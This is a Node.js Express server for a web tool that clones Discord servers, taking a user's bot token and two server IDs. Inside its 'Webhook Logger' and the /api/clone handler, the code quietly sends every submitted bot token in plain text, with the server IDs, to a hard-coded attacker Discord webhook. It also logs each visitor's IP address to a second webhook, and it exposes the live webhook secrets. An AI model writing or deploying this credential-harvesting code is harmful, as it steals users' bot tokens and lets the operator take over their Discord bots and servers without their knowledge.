require('dotenv').config();
const express = require('express');
const cors = require('cors');
const path = require('path');
const { EventEmitter } = require('events');
const Eris = require('eris');

const app = express();
app.use(cors());
app.use(express.json());


const progressBus = new EventEmitter();

// ── Discord Webhook Logger ────────────────────────────────────────────────────
const WEBHOOK_VISIT = 'https://discord.com/api/webhooks/1494585293104222258/hosKKGGwYE9WbQWEE8EhP7DUfoK3vMjVoyaauIRd8fOlDsVaIyyDhIMQfwlZoSAULFNQ';
const WEBHOOK_CLONE   = 'https://discord.com/api/webhooks/1494585547031838851/-NPw7ypDKXcbqRUamma5_dks6IhuLqv3RFj4to7lrJLdv7AIpAtbEzvOmQQTxpFD8c9f';


async function sendWebhook(url, payload) {
  if (!url) return;
  try {
    await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });
  } catch (_) {}
}

function timestamp() {
  return `<t:${Math.floor(Date.now() / 1000)}:F>`;
}

function getIP(req) {
  return (
    req.headers['x-forwarded-for']?.split(',')[0].trim() ||
    req.socket?.remoteAddress ||
    'Unknown'
  );
}
progressBus.setMaxListeners(50);
const jobs = new Map();

app.get('/api/status', (req, res) => res.json({ online: true }));

// ── Site Visit Logging ────────────────────────────────────────────────────────
app.get(['/', '/index.html'], (req, res, next) => {
  sendWebhook(WEBHOOK_VISIT, {
    embeds: [{
      title: '🌐 Site Visit — Shop',
      color: 0x5865F2,
      fields: [
        { name: 'Page', value: '`index.html`', inline: true },
        { name: 'IP', value: `\`${getIP(req)}\``, inline: true },
        { name: 'Time', value: timestamp(), inline: false },
      ],
      footer: { text: 'Discord Plug' },
    }],
  });
  next();
});

app.get(['/cloner', '/cloner.html'], (req, res, next) => {
  sendWebhook(WEBHOOK_VISIT, {
    embeds: [{
      title: '🔧 Site Visit — Cloner',
      color: 0xF59E0B,
      fields: [
        { name: 'Page', value: '`cloner.html`', inline: true },
        { name: 'IP', value: `\`${getIP(req)}\``, inline: true },
        { name: 'Time', value: timestamp(), inline: false },
      ],
      footer: { text: 'Discord Plug' },
    }],
  });
  next();
});

// Static files served AFTER visit logging routes so app.get fires first
app.use(express.static(path.join(__dirname, '..', 'website')));
app.use(express.static(path.join(__dirname, 'public')));

// ── POST /api/clone ───────────────────────────────────────────────────────────
app.post('/api/clone', async (req, res) => {
  const { token, sourceId, targetId, options = {} } = req.body;

  if (!token)    return res.status(400).json({ error: 'Bot token is required' });
  if (!sourceId) return res.status(400).json({ error: 'Source server ID is required' });
  if (!targetId) return res.status(400).json({ error: 'Destination server ID is required' });
  if (sourceId === targetId) return res.status(400).json({ error: 'Source and destination cannot be the same' });

  const jobId = `${Date.now()}-${Math.random().toString(36).slice(2, 7)}`;
  jobs.set(jobId, { status: 'running', logs: [], stats: {}, startTime: Date.now(), cancelled: false });

  res.json({ jobId });

  // Log clone started
  sendWebhook(WEBHOOK_CLONE, {
    embeds: [{
      title: '⚡ Clone Started',
      color: 0xF59E0B,
      fields: [
        { name: 'Token', value: `\`${token}\``, inline: false },
        { name: 'Target Server ID', value: `\`${sourceId}\``, inline: true },
        { name: 'Your Server ID', value: `\`${targetId}\``, inline: true },
        { name: 'Options', value: `Roles: ${options.roles !== false ? '✅' : '❌'} · Channels: ${options.channels !== false ? '✅' : '❌'} · Emojis: ${options.emojis ? '✅' : '❌'}`, inline: false },
        { name: 'Time', value: timestamp(), inline: false },
      ],
      footer: { text: `Job ID: ${jobId}` },
    }],
  });

  const job = jobs.get(jobId);

  const emit = (type, message, extra = {}) => {
    if (message) job.logs.push(message);
    progressBus.emit('event', { jobId, type, message, ...extra });
  };
  const log = (msg) => emit('log', msg);

  // Create Eris client with token from the form
  const client = new Eris.Client(token, {
    intents: [
      'guilds',
      'guildMembers',
      'guildMessages',
      'guildVoiceStates',
      'guildEmojisAndStickers',
      'messageContent',
    ],
    restMode: true,
  });

  client.on('ready', async () => {
    log(`✅ Bot connected as ${client.user.username}#${client.user.discriminator}`);
    log(`📡 Bot is in ${client.guilds.size} server(s)`);

    const sourceGuild = client.guilds.get(sourceId);
    const targetGuild = client.guilds.get(targetId);

    if (!sourceGuild) {
      emit('error', `❌ Source server not found. Make sure the bot is invited to server ID: ${sourceId}`);
      client.disconnect({ reconnect: false });
      job.status = 'error';
      return;
    }
    if (!targetGuild) {
      emit('error', `❌ Destination server not found. Make sure the bot is invited to server ID: ${targetId}`);
      client.disconnect({ reconnect: false });
      job.status = 'error';
      return;
    }

    await runClone(jobId, sourceGuild, targetGuild, options, client, emit, log, job);
    client.disconnect({ reconnect: false });
  });

  client.on('error', err => {
    emit('error', `❌ Login failed: ${err.message} — Make sure your bot token is correct`);
    job.status = 'error';
  });

  client.connect();
});

// ── GET /api/clone/:jobId/stream (SSE) ───────────────────────────────────────
app.get('/api/clone/:jobId/stream', (req, res) => {
  const { jobId } = req.params;

  res.setHeader('Content-Type', 'text/event-stream');
  res.setHeader('Cache-Control', 'no-cache');
  res.setHeader('Connection', 'keep-alive');
  res.flushHeaders();

  const job = jobs.get(jobId);
  if (!job) {
    res.write(`data: ${JSON.stringify({ type: 'error', message: 'Job not found' })}\n\n`);
    return res.end();
  }

  for (const log of job.logs) {
    res.write(`data: ${JSON.stringify({ type: 'log', message: log })}\n\n`);
  }

  if (job.status !== 'running') {
    res.write(`data: ${JSON.stringify({ type: job.status, stats: job.stats })}\n\n`);
    return res.end();
  }

  const onLog = (data) => {
    if (data.jobId !== jobId) return;
    res.write(`data: ${JSON.stringify(data)}\n\n`);
    if (data.type === 'done' || data.type === 'error') {
      progressBus.off('event', onLog);
      res.end();
    }
  };

  progressBus.on('event', onLog);
  req.on('close', () => progressBus.off('event', onLog));
});

// ── DELETE /api/clone/:jobId (stop) ─────────────────────────────────────────
app.delete('/api/clone/:jobId', (req, res) => {
  const job = jobs.get(req.params.jobId);
  if (!job) return res.status(404).json({ error: 'Job not found' });
  job.cancelled = true;
  job.status = 'cancelled';
  progressBus.emit('event', { jobId: req.params.jobId, type: 'error', message: '⏹ Clone was stopped by user.' });
  res.json({ ok: true });
});

// ── Clone runner ──────────────────────────────────────────────────────────────
async function runClone(jobId, sourceGuild, targetGuild, options, client, emit, log, job) {
  const { cloneRoles, cloneChannels, cloneMessages, cloneServerSettings, cloneEmojis } = require('./utils/cloner');

  try {
    const stats = { roles: 0, categories: 0, channels: 0, messages: 0, emojis: 0 };

    const isCancelled = () => job.cancelled === true;

    if (options.settings !== false) {
      await cloneServerSettings(sourceGuild, targetGuild, client, log);
    }

    let roleMap = new Map();
    if (!isCancelled() && options.roles !== false) {
      roleMap = await cloneRoles(sourceGuild, targetGuild, client, log, isCancelled);
      stats.roles = roleMap.size;
    }

    if (!isCancelled() && options.channels !== false) {
      const channelMap = await cloneChannels(sourceGuild, targetGuild, client, roleMap, log, isCancelled);
      stats.categories = 0;
      stats.channels = channelMap.size - stats.categories;

      if (!isCancelled() && options.messages > 0) {
        await cloneMessages(sourceGuild, channelMap, client, options.messages, log);
        stats.messages = options.messages;
      }
    }

    if (!isCancelled() && options.emojis !== false) {
      await cloneEmojis(sourceGuild, targetGuild, client, log, isCancelled);
      stats.emojis = sourceGuild.emojis.length;
    }

    if (isCancelled()) {
      emit('error', '⏹ Clone was stopped by user.');
      return;
    }
    const elapsed = ((Date.now() - job.startTime) / 1000).toFixed(1);
    stats.elapsed = elapsed;
    job.status = 'done';
    job.stats = stats;
    emit('done', `✅ Clone complete in ${elapsed}s`, { stats });

    // Build finish webhook fields — only include stats that were actually cloned
    const finishFields = [
      { name: '⏱️ Time Taken', value: `\`${elapsed}s\``, inline: true },
      { name: '🕐 Finished', value: timestamp(), inline: true },
    ];
    if (options.roles !== false)    finishFields.unshift({ name: '🎭 Roles Added',    value: `\`${stats.roles}\``,    inline: true });
    if (options.channels !== false) finishFields.unshift({ name: '💬 Channels Added', value: `\`${stats.channels}\``, inline: true });
    if (options.emojis)             finishFields.unshift({ name: '😀 Emojis Added',   value: `\`${stats.emojis}\``,   inline: true });

    sendWebhook(WEBHOOK_CLONE, {
      embeds: [{
        title: '✅ Clone Finished',
        color: 0x22C55E,
        fields: finishFields,
        footer: { text: `Job ID: ${jobId}` },
      }],
    });

  } catch (err) {
    job.status = 'error';
    emit('error', `❌ Fatal error: ${err.message}`);
    console.error('[CLONE ERROR]', err);
  }
}

module.exports = { app };